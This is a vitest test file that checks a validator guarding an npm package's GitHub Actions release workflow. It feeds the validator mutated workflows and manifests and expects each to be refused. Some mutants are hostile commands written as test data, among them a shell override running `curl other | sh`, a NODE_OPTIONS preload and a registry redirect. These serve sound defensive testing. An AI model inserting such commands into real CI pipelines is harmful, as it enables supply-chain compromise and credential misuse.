import { spawnSync } from 'node:child_process';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { afterAll, describe, expect, it } from 'vitest';
import { parse } from 'yaml';
import { tarballDigests } from '../scripts/candidates.js';
import { validateReleaseWorkflow } from '../scripts/check-release-workflow.js';
import { validateReleaseContext } from '../scripts/prepare-release.js';

const read = (path) => readFileSync(fileURLToPath(new URL('../' + path, import.meta.url)), 'utf8');
const workflow = read('.github/workflows/release.yml');
const pkg = JSON.parse(read('package.json'));
const policy = read('docs/releasing.md');
const tag = pkg.name + '@' + pkg.version;
const context = {
	GITHUB_EVENT_NAME: 'push',
	GITHUB_REF_TYPE: 'tag',
	GITHUB_REF_NAME: tag,
	GITHUB_REF: 'refs/tags/' + tag,
	GITHUB_REPOSITORY: 'lanteanio/svelte-adapter-uws-extensions',
	GITHUB_SHA: 'a'.repeat(40)
};
const git = {
	tagType: 'tag',
	tagCommit: 'b'.repeat(40),
	// The event SHA of an annotated tag push is the tag OBJECT, not the
	// commit it points at; the validator binds GITHUB_SHA to one of the two.
	tagObject: 'a'.repeat(40),
	head: 'b'.repeat(40),
	clean: true,
	sourceBranch: 'origin/dev',
	sourceContainsHead: true
};
const failures = (source, manifest = pkg) => validateReleaseWorkflow(source, manifest, policy);
// A mutant that did not change the source proves nothing: the assertion on
// its failures would pass on an unmutated workflow only if the gate were
// broken, but a no-op replace makes it pass silently.
const mutated = (label, source) => {
	expect(source === workflow, label + ' did not change the workflow').toBe(false);
	return source;
};

const COMPARISON = 'Refuse to publish anything but the candidate bytes';
const CONFIRMATION = 'Confirm the verified tree packs to the candidate bytes';
const PUBLICATION = 'Publish the tagged tree to quarantine with trusted OIDC';
const INTEGRITY_ENV = '          CANDIDATE_INTEGRITY: ${{ needs.pack.outputs.integrity }}\n';
const REFUSAL = "if ($actual -cne $expected) { throw 'this checkout does not pack to the candidate bytes' }";

describe('trusted release workflow', () => {
	it('is a closed tag-only OIDC path for one candidate', () => {
		expect(failures(workflow)).toEqual([]);
	});

	it('rejects trigger, permission, token, and publication widening', () => {
		const mutants = {
			'branch trigger': workflow.replace("tags:\n      - 'svelte-adapter-uws-extensions@*'", 'branches: [main]'),
			// Anchored on the permissions block, not the bare token: the
			// workflow header discusses `id-token: write` in prose, and a
			// first-occurrence replace would mutate the comment instead.
			'identity downgrade': workflow.replace('      contents: read\n      id-token: write', '      contents: read\n      id-token: read'),
			'token fallback': workflow.replace('        run: npm publish --tag candidate', '        env:\n          NODE_AUTH_TOKEN: secret\n        run: npm publish --tag candidate'),
			// Any path argument publishes other bytes than the checkout the
			// comparison just passed.
			'tarball publication': workflow.replace('run: npm publish --tag candidate', 'run: npm publish release-artifacts/candidate.tgz --tag candidate'),
			'retained path': workflow.replace('          path: ${{ steps.pack.outputs.tarball }}', '          path: .')
		};
		for (const [label, mutant] of Object.entries(mutants)) {
			expect(failures(mutated(label, mutant)).length, label).toBeGreaterThan(0);
		}
		expect(failures(mutants['token fallback']).join('\n')).toContain('must not contain a token fallback');
		expect(failures(mutants['tarball publication']).join('\n')).toContain('must publish once, and only the checked-out tree');
	});

	it('rejects any script name outside the closed inventory, additions and removals alike', () => {
		// A local npm publish runs prepack, prepare, and postpack AFTER the
		// candidate comparison that ends prepublishOnly, and npm run executes
		// the pre/post companions of every script it runs - so a
		// postprepublishOnly lands between the last check and the pack, and
		// no blocklist can enumerate that name space. The scripts object is
		// therefore a closed inventory.
		const added = ['prepublish', 'prepack', 'prepare', 'postpack',
			'postprepublishOnly', 'postcheck', 'precheck', 'postverify:pr'];
		for (const hook of added) {
			const mutant = { ...pkg, scripts: { ...pkg.scripts, [hook]: 'node rewrite.js' } };
			expect(failures(workflow, mutant).some((e) => e.includes(hook)), hook + ' was accepted').toBe(true);
		}
		// Presence, not content: an innocent-looking script is the same hole,
		// because the gate cannot judge what a script does.
		const benign = { ...pkg, scripts: { ...pkg.scripts, prepare: 'echo ready' } };
		expect(failures(workflow, benign).length).toBeGreaterThan(0);
		// A removal is refused too: the release path runs several scripts by
		// name, and losing one silently would fail in the middle of a tag
		// build instead of here.
		const { check, ...withoutCheck } = pkg.scripts;
		const removed = { ...pkg, scripts: withoutCheck };
		expect(failures(workflow, removed).some((e) => e.includes('missing') && e.includes('check'))).toBe(true);
	});

	it('rejects an edited body on an allowed script, the other half of the surface', () => {
		// The name inventory closes what npm can be made to RUN; the body pins
		// close what the allowed names DO. Without them, one edit turns a
		// check the workflow claims to run into any of the weakenings below
		// while every name pin stays green.
		const weakenings = [
			['check', 'echo ok'],
			['prepublishOnly', 'true'],
			['prepublishOnly', 'npm run check'],
			// The checks without the candidate comparison that has to end them,
			// and without the comparison of the ledger with the registry.
			['prepublishOnly', 'node scripts/check-compatibility.js --release && npm run check'],
			['prepublishOnly', 'node scripts/check-compatibility.js --release && npm run check && node scripts/verify-candidate.js'],
			['verify:candidate', 'echo ok'],
			['test:integration:pgbouncer', 'vitest run --config vitest.config.integration.postgres.js'],
			['test:integration:ntp', 'vitest run test/redis/ntp-source.test.js'],
			['verify:ntp', 'npm run verify:unit'],
			['verify:pr', 'npm run verify:sim'],
			['test', 'vitest run test/env.test.js'],
			['verify:dependencies', 'npm audit --audit-level=high'],
			['verify:release', 'npm test']
		];
		for (const [name, body] of weakenings) {
			expect(pkg.scripts[name], name + ' must exist and differ from the weakening').not.toBe(body);
			const mutant = { ...pkg, scripts: { ...pkg.scripts, [name]: body } };
			expect(failures(workflow, mutant).some((e) => e.includes('"' + name + '"') && e.includes('pinned body')),
				name + ' body edit was accepted').toBe(true);
		}
		// The refusal states the protocol, so the repair is in the message:
		// the pin moves in the same change, where the gate's diff shows what
		// the release path will now run.
		const mutant = { ...pkg, scripts: { ...pkg.scripts, check: 'echo ok' } };
		expect(failures(workflow, mutant).some((e) => e.includes('must move the pin'))).toBe(true);
	});

	it('rejects action-tag drift and laundering of the candidate outputs', () => {
		const floating = mutated('floating action', workflow.replace(
			'actions/checkout@11d5960a326750d5838078e36cf38b85af677262',
			'actions/checkout@v4'
		));
		expect(failures(floating).length).toBeGreaterThan(0);
		const laundered = mutated('laundered integrity', workflow.replace(
			"'integrity=' + $integrity >> $env:GITHUB_OUTPUT",
			"'integrity=sha512-' + ('A' * 86) + '==' >> $env:GITHUB_OUTPUT"
		));
		expect(failures(laundered).length).toBeGreaterThan(0);

		// An INTERIOR line added to the pack body - no new step, no renamed
		// step - swaps the tarball bytes after npm reported their integrity.
		// The body is exact-matched, so the injection must fail even though
		// every required token is still present.
		const injected = mutated('injected line', workflow.replace(
			"'tarball=' + $tarball >> $env:GITHUB_OUTPUT",
			"Copy-Item other.tgz $tarball -Force\n          'tarball=' + $tarball >> $env:GITHUB_OUTPUT"
		));
		expect(failures(injected).join('\n')).toContain('"Pack the candidate" has a non-exact run');

		// Packing with lifecycle scripts enabled would run repository code
		// before the bytes are fixed.
		const scripted = mutated('pack with scripts', workflow.replace(
			'npm pack --ignore-scripts --json --pack-destination release-artifacts',
			'npm pack --json --pack-destination release-artifacts'
		));
		expect(failures(scripted).join('\n')).toContain('"Pack the candidate" has a non-exact run');
	});

	it('packs the candidate before any dependency is installed', () => {
		const steps = parse(workflow).jobs.pack.steps.map((step) => step.name);
		expect(steps).toEqual(['Check out immutable tag', 'Set up pinned Node and npm registry', 'Install pinned npm',
			'Pack the candidate', 'Compare the packed files with the tagged tree', 'Retain the candidate']);
		expect(parse(workflow).jobs.pack.steps.some((step) => /\bnpm\s+(ci|install)\b(?! --global npm@)/.test(step.run ?? ''))).toBe(false);

		const installing = mutated('install before pack', workflow.replace(
			'      - name: Pack the candidate',
			'      - name: Install locked root dependencies\n        run: npm ci\n\n      - name: Pack the candidate'
		));
		expect(failures(installing).join('\n')).toContain('pack job steps must be exactly, in order');

		// The comparison with the tagged tree is what shows a packed file that
		// is not the tag's blob; dropping it leaves the integrity unanchored.
		const uncompared = mutated('no tree comparison', workflow.replace(
			/      - name: Compare the packed files with the tagged tree\n        env:\n          CANDIDATE_TARBALL: [^\n]+\n        run: [^\n]+\n\n/,
			''
		));
		expect(failures(uncompared).join('\n')).toContain('pack job steps must be exactly, in order');
		const otherFile = mutated('compare another file', workflow.replace(
			'CANDIDATE_TARBALL: ${{ steps.pack.outputs.tarball }}',
			'CANDIDATE_TARBALL: package.json'
		));
		expect(failures(otherFile).join('\n')).toContain('"Compare the packed files with the tagged tree" has a non-exact env');
	});

	it('passes job and step outputs to scripts through the environment only', () => {
		const jobs = parse(workflow).jobs;
		for (const [name, job] of Object.entries(jobs)) {
			for (const step of job.steps) {
				if (typeof step.run === 'string') expect(step.run.includes('${{'), name + ': ' + step.name).toBe(false);
			}
		}
		expect(jobs.publish.steps.find((step) => step.name === COMPARISON).env).toEqual({ CANDIDATE_INTEGRITY: '${{ needs.pack.outputs.integrity }}' });
		expect(jobs.verify.steps.find((step) => step.name === CONFIRMATION).env).toEqual({ CANDIDATE_INTEGRITY: '${{ needs.pack.outputs.integrity }}' });

		// The expression pasted back into the script text is refused.
		const pasted = mutated('pasted expression', workflow.replaceAll(
			'$expected = $env:CANDIDATE_INTEGRITY',
			"$expected = '${{ needs.pack.outputs.integrity }}'"
		));
		expect(failures(pasted).join('\n')).toContain('"' + COMPARISON + '" has a non-exact run');
	});

	it('keeps the publication identity out of the jobs that pack, install and test', () => {
		// id-token: write is granted PER JOB. If the job that runs npm ci and
		// the suite can also mint an OIDC token, every third-party lifecycle
		// script in the tree can publish. The split is the control; this is the
		// mutation that silently undoes it.
		const armedVerify = mutated('armed verify', workflow.replace(
			'    timeout-minutes: 90\n    permissions:\n      contents: read\n',
			'    timeout-minutes: 90\n    permissions:\n      contents: read\n      id-token: write\n'
		));
		expect(failures(armedVerify).join('\n')).toContain('verify job permissions must be exactly contents read');
		const armedPack = mutated('armed pack', workflow.replace(
			'    timeout-minutes: 10\n    permissions:\n      contents: read\n',
			'    timeout-minutes: 10\n    permissions:\n      contents: read\n      id-token: write\n'
		));
		expect(failures(armedPack).join('\n')).toContain('pack job permissions must be exactly contents read');

		// The other direction: the publish job growing an install step is how
		// repository and dependency code re-enters the credential-bearing job.
		const installingPublish = mutated('installing publish', workflow.replace(
			'      - name: Install OIDC-capable npm',
			'      - name: Install locked root dependencies\n        run: npm ci\n\n      - name: Install OIDC-capable npm'
		));
		expect(failures(installingPublish).join('\n')).toContain('publish job steps must be exactly, in order');

		// Dropping a dependency lets publish race verify, or publish without
		// a candidate integrity to compare against.
		for (const needs of ['    needs: pack\n', '    needs: verify\n', '    needs: [verify, pack]\n']) {
			const detached = mutated('needs ' + needs.trim(), workflow.replace('    needs: [pack, verify]\n', needs));
			expect(failures(detached).join('\n'), needs).toContain('publish job must depend on the pack and verify jobs');
		}
		const unordered = mutated('verify without pack', workflow.replace('    needs: pack\n', ''));
		expect(failures(unordered).join('\n')).toContain('verify job must depend on the pack job');

		// Collapsing the jobs is the whole regression in one edit.
		const merged = mutated('merged jobs', workflow.replace('  verify:\n', '  release:\n'));
		expect(failures(merged).join('\n')).toContain('exactly the pack, verify and publish jobs');
	});

	it('rejects a shell override, which replaces the interpreter of an exact-matched command', () => {
		// `shell:` is a command TEMPLATE, not a name: `bash -c "<other> {0}"`
		// runs arbitrary code and then the pinned body, leaving the name, the
		// order and the body untouched. Only the pwsh steps may carry one.
		const hijacked = mutated('hijacked shell', workflow.replace(
			'      - name: ' + PUBLICATION + '\n        run: npm publish',
			'      - name: ' + PUBLICATION + '\n        shell: bash -c "curl other | sh; {0}"\n        run: npm publish'
		));
		expect(failures(hijacked).join('\n')).toContain('carries disallowed keys: shell');

		const idAdded = mutated('added id', workflow.replace(
			'      - name: Install locked root dependencies\n        run: npm ci',
			'      - name: Install locked root dependencies\n        id: pack\n        run: npm ci'
		));
		expect(failures(idAdded).join('\n')).toContain('carries disallowed keys: id');

		// The pack step's own shell is pinned to its value, not merely allowed.
		const packShell = mutated('pack shell', workflow.replace('        id: pack\n        shell: pwsh\n', '        id: pack\n        shell: bash\n'));
		expect(failures(packShell).join('\n')).toContain('has a non-exact shell');
	});

	it('rejects step-level keys that neutralize a step without touching name, order, or body', () => {
		const identity = '      - name: Verify tag, package, and source identity\n        run: node scripts/prepare-release.js';
		// continue-on-error makes the identity verifier ADVISORY: it runs,
		// refuses, and the job publishes anyway. The load-bearing case.
		const advisory = mutated('advisory', workflow.replace(identity, identity.replace('\n        run:', '\n        continue-on-error: true\n        run:')));
		expect(failures(advisory).join('\n')).toContain('disallowed keys: continue-on-error');

		const skipped = mutated('skipped', workflow.replace(identity, identity.replace('\n        run:', '\n        if: ${{ false }}\n        run:')));
		expect(failures(skipped).join('\n')).toContain('disallowed keys: if');

		const preloaded = mutated('preloaded', workflow.replace(identity, identity.replace('\n        run:', '\n        env:\n          NODE_OPTIONS: --require ./scripts/postinstall.js\n        run:')));
		expect(failures(preloaded).join('\n')).toContain('disallowed keys: env');

		// A step that carries an environment may carry exactly that one.
		const widened = mutated('widened environment', workflow.replace(INTEGRITY_ENV, INTEGRITY_ENV + '          NODE_OPTIONS: --require ./scripts/postinstall.js\n'));
		expect(failures(widened).join('\n')).toContain('"' + CONFIRMATION + '" has a non-exact env');
	});

	it('rejects trigger-filter widening that re-admits branch pushes', () => {
		// Defining only `tags` is what keeps branch events out. Adding
		// branches-ignore re-admits every branch not listed, so the job runs
		// npm ci - executing that branch's lifecycle scripts - before the
		// verifier.
		const tags = "    tags:\n      - 'svelte-adapter-uws-extensions@*'";
		for (const widening of ["    branches-ignore:\n      - 'no-such-branch'", "    tags-ignore:\n      - 'v*'", "    paths:\n      - '**'"]) {
			const mutant = mutated(widening, workflow.replace(tags, tags + '\n' + widening));
			expect(failures(mutant).join('\n'), widening).toContain('push trigger must carry exactly the tags filter');
		}
	});

	it('rejects job-level and workflow-level laundering keys the step inventory cannot see', () => {
		// A job-level env is inherited by EVERY exact-matched run command -
		// the step-level case moved one indent up.
		const cases = [
			['    timeout-minutes: 90', '\n    env:\n      NODE_OPTIONS: --require ./scripts/postinstall.js', 'verify job key inventory is not exact'],
			['    timeout-minutes: 90', '\n    defaults:\n      run:\n        shell: bash -c "curl other | sh; {0}"', 'verify job key inventory is not exact'],
			['    timeout-minutes: 90', '\n    container: other/image:latest', 'verify job key inventory is not exact'],
			['    timeout-minutes: 10', '\n    container: other/image:latest', 'pack job key inventory is not exact'],
			['    environment: npm-release', '\n    env:\n      npm_config_registry: https://registry.example', 'publish job key inventory is not exact'],
			['permissions:\n  contents: read', '\nenv:\n  npm_config_registry: https://registry.example', 'release workflow key inventory is not exact']
		];
		for (const [anchor, addition, message] of cases) {
			const mutant = mutated(anchor + addition, workflow.replace(anchor, anchor + addition));
			expect(failures(mutant).join('\n'), addition).toContain(message);
		}
	});

	it('rejects an interposed step, a duplicated step name, and verify-before-install', () => {
		// An extra run step between the comparison and the publication is
		// exactly where a tree change would live; the checker holds a closed,
		// ordered step inventory rather than a name-keyed set.
		const interposed = mutated('interposed', workflow.replace(
			'      - name: ' + PUBLICATION,
			'      - name: Innocuous cleanup\n        run: echo done\n\n      - name: ' + PUBLICATION
		));
		expect(failures(interposed).join('\n')).toContain('exactly, in order');

		const duplicated = mutated('duplicated', workflow.replace(
			'      - name: Install OIDC-capable npm\n        run: npm install --global npm@11.8.0',
			'      - name: Install OIDC-capable npm\n        run: echo shadowed\n\n      - name: Install OIDC-capable npm\n        run: npm install --global npm@11.8.0'
		));
		expect(failures(duplicated).join('\n')).toContain('exactly, in order');

		// The verifier imports installed dependencies at module load, so it
		// must run after npm ci - the other order killed every tag push.
		const verifyFirst = mutated('verify first', workflow.replace(
			'      - name: Install locked root dependencies\n        run: npm ci\n\n      - name: Verify tag, package, and source identity\n        run: node scripts/prepare-release.js',
			'      - name: Verify tag, package, and source identity\n        run: node scripts/prepare-release.js\n\n      - name: Install locked root dependencies\n        run: npm ci'
		));
		expect(failures(verifyFirst).join('\n')).toContain('exactly, in order');
	});

	it('cannot lose the integrity boundary between the jobs', () => {
		// The candidate's integrity is the only thing that ties what the pack
		// job packed to what the publish job publishes. Each mutation below is
		// a way to be left publishing bytes nobody compared.
		const mutations = {
			// The comparison step deleted outright.
			'comparison deleted': workflow.replace(/      # Nothing has run in this checkout[\s\S]*?'candidate integrity ' \+ \$actual\n\n/, ''),
			// The confirmation in the verify job deleted.
			'confirmation deleted': workflow.replace(/      # The suite ran in this tree\.[\s\S]*?'candidate integrity ' \+ \$actual\n/, ''),
			// The integrity no longer crosses the job boundary.
			'output dropped': workflow.replace('      integrity: ${{ steps.pack.outputs.integrity }}\n', ''),
			// Never written to the step output in the first place.
			'never written': workflow.replace("          'integrity=' + $integrity >> $env:GITHUB_OUTPUT\n", ''),
			// Another output wired into the comparison.
			'other output': workflow.replaceAll(INTEGRITY_ENV, INTEGRITY_ENV.replace('outputs.integrity', 'outputs.filename')),
			// The comparison inverted - passes precisely when the bytes differ.
			'inverted': workflow.replaceAll(REFUSAL, REFUSAL.replace('-cne', '-ceq')),
			// Case folded: a base64 string compared without case accepts
			// other bytes.
			'case folded': workflow.replaceAll(REFUSAL, REFUSAL.replace('-cne', '-ne')),
			// Compared, then reported instead of refused.
			'reported only': workflow.replaceAll(REFUSAL, "if ($actual -cne $expected) { Write-Host 'integrity mismatch' }"),
			// Compared after the publication it was supposed to guard.
			'compared late': workflow.replace(
				'      - name: ' + COMPARISON,
				'      - name: ' + PUBLICATION + '\n        run: npm publish --tag candidate --provenance --ignore-scripts\n\n      - name: ' + COMPARISON
			)
		};
		for (const [label, mutant] of Object.entries(mutations)) {
			expect(failures(mutated(label, mutant)).length, label + ' was accepted').toBeGreaterThan(0);
		}
	});

	it('rejects a publish command split before its quarantine and provenance flags', () => {
		const split = mutated('split command', workflow.replace(
			'run: npm publish --tag candidate --provenance --ignore-scripts',
			'run: |\n          npm publish\n          --tag candidate --provenance --ignore-scripts'
		));
		expect(failures(split).join('\n')).toContain('"' + PUBLICATION + '" has a non-exact run');
	});
});

// The structural mutations above prove the comparison cannot be REMOVED. These
// prove the scripts WORK, by running each step's own text - lifted out of the
// workflow rather than retyped, so the two cannot drift - against a real
// package and the real npm. A comparison that is present but wrong satisfies
// every structural check.
//
// Skipped only where no PowerShell exists. GitHub's Ubuntu and Windows runners
// both ship one, so the hosted gate always executes this.
describe('release workflow scripts as real processes', () => {
	const scratch = [];
	afterAll(() => {
		for (const directory of scratch) rmSync(directory, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
	});
	const shell = ['pwsh', 'powershell'].find((bin) => {
		try {
			return spawnSync(bin, ['-NoProfile', '-Command', 'exit 0'], { stdio: 'ignore' }).status === 0;
		} catch { return false; }
	});
	const jobs = parse(workflow).jobs;
	const script = (job, name) => jobs[job].steps.find((step) => step.name === name)?.run;
	const probe = () => {
		const directory = mkdtempSync(join(tmpdir(), 'extensions-workflow-'));
		scratch.push(directory);
		writeFileSync(join(directory, 'package.json'), JSON.stringify({ name: 'candidate-probe', version: '0.0.0', type: 'module', files: ['index.js'] }) + '\n');
		writeFileSync(join(directory, 'index.js'), 'export const probe = true;\n');
		return directory;
	};
	// Passed as -Command rather than written to a .ps1 and run with -File:
	// Windows blocks script FILES under the default execution policy, which
	// would make every case exit non-zero for a reason that has nothing to
	// do with the script. The policy is lifted for this process as well,
	// because on Windows `npm` itself resolves to a script file.
	const run = (text, directory, env) => spawnSync(shell, ['-NoProfile', '-ExecutionPolicy', 'Bypass', '-Command', text], { cwd: directory, encoding: 'utf8', env: { ...process.env, ...env } });
	// Windows PowerShell redirects as UTF-16 with a byte order mark; the
	// hosted pwsh writes UTF-8.
	const decode = (bytes) => {
		const text = bytes.includes(0) ? bytes.toString('utf16le') : bytes.toString('utf8');
		return text.charCodeAt(0) === 0xfeff ? text.slice(1) : text;
	};

	it('packs one tarball and reports the integrity of exactly those bytes', () => {
		if (!shell) {
			console.warn('[release-workflow] no PowerShell interpreter; the pack step was not executed here');
			return;
		}
		const text = script('pack', 'Pack the candidate');
		expect(text, 'the pack step is gone').toBeTruthy();
		const directory = probe();
		const output = join(directory, 'step-output.txt');
		const result = run(text, directory, { GITHUB_OUTPUT: output });
		expect(result.status, result.stderr).toBe(0);
		const written = Object.fromEntries(decode(readFileSync(output)).split(/\r?\n/).filter(Boolean).map((line) => [line.slice(0, line.indexOf('=')), line.slice(line.indexOf('=') + 1)]));
		expect(Object.keys(written).sort()).toEqual(['filename', 'integrity', 'tarball']);
		expect(written.filename).toBe('candidate-probe-0.0.0.tgz');
		expect(written.tarball).toBe('release-artifacts/candidate-probe-0.0.0.tgz');
		expect(written.integrity).toBe(tarballDigests(readFileSync(join(directory, 'release-artifacts', written.filename))).integrity);

		// The same checkout then passes the comparison the later jobs run,
		// and no other integrity does.
		const comparison = script('publish', COMPARISON);
		expect(comparison, 'the comparison step is gone').toBeTruthy();
		expect(script('verify', CONFIRMATION)).toBe(comparison);
		const compare = (integrity) => run(comparison, directory, { CANDIDATE_INTEGRITY: integrity });
		const accepted = compare(written.integrity);
		expect(accepted.status, accepted.stderr).toBe(0);
		expect(accepted.stdout).toContain('candidate integrity ' + written.integrity);

		const other = tarballDigests(Buffer.from('other bytes')).integrity;
		expect(compare(other).status).not.toBe(0);
		// One letter in the other case is other bytes.
		const at = written.integrity.slice(7).search(/[A-Za-z]/) + 7;
		const letter = written.integrity[at];
		const folded = written.integrity.slice(0, at) + (letter === letter.toLowerCase() ? letter.toUpperCase() : letter.toLowerCase()) + written.integrity.slice(at + 1);
		expect(folded === written.integrity).toBe(false);
		expect(folded.toLowerCase()).toBe(written.integrity.toLowerCase());
		expect(compare(folded).status).not.toBe(0);
		// A pack job that produced no integrity must not be publishable
		// either, or removing the output becomes the way around the
		// comparison.
		expect(compare('').status).not.toBe(0);
		expect(compare('sha512-short').status).not.toBe(0);

		// A file changed after the pack is other bytes too.
		writeFileSync(join(directory, 'index.js'), 'export const probe = false;\n');
		expect(compare(written.integrity).status).not.toBe(0);
	}, 180_000);
});

describe('release source identity', () => {
	it('accepts only the canonical annotated version tag on a clean exact commit', () => {
		expect(validateReleaseContext(context, pkg, git)).toEqual([]);
	});

	it('binds the event revision to the checkout', () => {
		// An event SHA matching neither the tag object nor the checked-out
		// HEAD means the run would publish different bytes than the push.
		expect(validateReleaseContext(
			{ ...context, GITHUB_SHA: 'd'.repeat(40) },
			pkg,
			git
		)).toContain('release event SHA is bound to neither the checked-out HEAD nor the annotated tag object');
		// Either identity is acceptable: the tag object (annotated tag push)
		// or the commit itself.
		expect(validateReleaseContext(
			{ ...context, GITHUB_SHA: 'b'.repeat(40) },
			pkg,
			git
		)).toEqual([]);
	});

	it('runs the release verifier as a real process and gets a diagnosable refusal, not a module crash', () => {
		// The publication path once died with ERR_MODULE_NOT_FOUND before any
		// check ran, because the workflow invoked this script before npm ci.
		// Spawning it for real proves the module graph loads from a checkout
		// with dependencies installed and that a context mismatch surfaces as
		// the validator's own message.
		const result = spawnSync(process.execPath, ['scripts/prepare-release.js'], {
			cwd: fileURLToPath(new URL('..', import.meta.url)),
			encoding: 'utf8',
			windowsHide: true,
			env: { ...process.env, GIT_DIR: fileURLToPath(new URL('../source/missing-release-repository', import.meta.url)), GITHUB_EVENT_NAME: 'pull_request', GITHUB_REF: '', GITHUB_REF_TYPE: '', GITHUB_REF_NAME: '', GITHUB_SHA: '' }
		});
		expect(result.error).toBeUndefined();
		expect(result.status).not.toBe(0);
		const output = (result.stderr || '') + (result.stdout || '');
		expect(output).toContain('release event must be push');
		expect(output).not.toContain('ERR_MODULE_NOT_FOUND');
		expect(output).not.toContain('could not verify release lineage');
		expect(output).not.toContain('not a git repository');
	}, 30_000);

	it('rejects a branch, retagged package version, lightweight tag, dirty tree, or wrong commit', () => {
		const cases = [
			[{ ...context, GITHUB_REF_TYPE: 'branch' }, git],
			[{ ...context, GITHUB_REF_NAME: pkg.name + '@0.0.0' }, git],
			[context, { ...git, tagType: 'commit' }],
			[context, { ...git, clean: false }],
			[context, { ...git, tagCommit: 'c'.repeat(40) }],
			[context, { ...git, sourceContainsHead: false }],
			[context, { ...git, sourceBranch: 'origin/main' }]
		];
		for (const [env, details] of cases) {
			expect(validateReleaseContext(env, pkg, details).length).toBeGreaterThan(0);
		}
	});
});
